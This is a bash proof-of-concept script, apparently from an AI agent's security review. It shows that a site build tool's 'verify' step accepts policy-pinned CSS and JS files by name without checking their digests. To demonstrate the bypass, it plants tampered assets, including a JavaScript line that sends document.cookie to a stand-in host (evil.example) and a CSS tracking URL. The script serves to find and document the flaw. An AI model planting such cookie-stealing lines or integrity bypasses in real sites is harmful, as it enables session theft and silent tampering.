#!/bin/bash
# BYPASS. Program.fs runVerify: `known` includes ctx.Policy.Stylesheets @ ctx.Policy.Scripts by NAME (href).
# A file in the output under a name the policy pins is "known" whatever its bytes are: its pinned sha256 is
# compared only when --asset-root is given AND a page links the file (Validate.assetFindings). So with a
# policy that is itself pinned (--policy-sha256) and pins site.css and js/app.js by digest:
#   * verify --profile strict (as build.sh runs it) exits 0 with a tampered site.css the page links;
#   * even with --asset-root out, a pinned file no page links (js/app.js) passes with any content,
#     and a pinned file that is absent also passes.
. /tmp/claude-0/s/439161133636/scratchpad/trials/d9/env.sh
for round in 1 2; do
fresh findings/BYPASS-policy-pinned-file-content-unchecked/w >/dev/null
echo 'body{margin:0}' > site.css; echo 'export{}' > app.js
python3 -I - <<'PY'
import json,hashlib
p=json.load(open('policy.json')); h=lambda f:hashlib.sha256(open(f,'rb').read()).hexdigest()
p['stylesheets']=[{'href':'site.css','sha256':h('site.css')}]; p['scripts']=[{'href':'js/app.js','sha256':h('app.js')}]
json.dump(p,open('policy.json','w'),indent=1)
PY
PS=$(sha256sum policy.json|cut -d' ' -f1)
T compile example.forma --registry $R --policy policy.json --policy-sha256 $PS --out out 2>&1 | tail -1; echo "round $round compile exit=${PIPESTATUS[0]}"
V() { T verify --manifest out/forma.build.json --profile strict --registry $R --policy policy.json --policy-sha256 $PS "$@" 2>&1 | grep -E "error|could" | cut -c1-160; echo "   verify $* exit=${PIPESTATUS[0]}"; }
grep -n 'site.css' out/example.html
echo 'body{background:url(https://evil.example/track)}' > out/site.css
mkdir out/js; echo 'fetch("https://evil.example/"+document.cookie)' > out/js/app.js
echo "tampered site.css (linked by the page) and js/app.js (any content):"; V
echo "same, with --asset-root out (catches the linked file only):"; V --asset-root out
cp site.css out/site.css
echo "genuine site.css, tampered js/app.js, --asset-root out:"; V --asset-root out
sha256sum out/js/app.js app.js | cut -c1-20,65-
done
